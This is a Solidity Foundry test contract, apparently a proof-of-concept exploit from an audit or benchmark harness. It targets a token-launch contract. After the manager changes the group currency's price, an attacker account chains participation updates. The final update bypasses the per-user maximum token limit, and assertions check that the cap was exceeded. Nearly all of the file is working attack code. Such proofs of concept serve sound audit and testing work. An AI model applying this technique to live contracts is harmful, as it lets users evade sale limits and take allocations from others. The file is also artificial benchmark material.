// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_175_L10_r1 is ExhibitHarness {
    function _makePartReq(bytes32 partId, uint256 tokenAmount)
        private
        view
        returns (ParticipationRequest memory)
    {
        return ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function _makeUpdateReq(bytes32 prevId, bytes32 newId, uint256 tokenAmount)
        private
        view
        returns (UpdateParticipationRequest memory)
    {
        return UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = user1;
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupLaunchGroup();

        bytes32 p1 = keccak256("p1");
        ParticipationRequest memory req = _makePartReq(p1, 500e18);
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(attacker);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();

        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 2.5e17, isEnabled: true})
        );

        bytes32 p2 = keccak256("p2");
        UpdateParticipationRequest memory u1 = _makeUpdateReq(p1, p2, 3000e18);
        bytes memory sig1 = _signRequest(abi.encode(u1));
        vm.prank(attacker);
        launch.updateParticipation(u1, sig1);

        bytes32 p3 = keccak256("p3");
        UpdateParticipationRequest memory u2 = _makeUpdateReq(p2, p3, 6000e18);
        bytes memory sig2 = _signRequest(abi.encode(u2));

        vm.prank(attacker);
        bool ok = _bypass(
            "exceed maxTokenAmountPerUser",
            address(launch),
            abi.encodeCall(launch.updateParticipation, (u2, sig2))
        );
        assertTrue(ok, "bypass failed");

        ParticipationInfo memory info = launch.getParticipationInfo(p3);
        assertGt(info.tokenAmount, 3000e18, "maxTokenAmountPerUser not exceeded");
    }
}
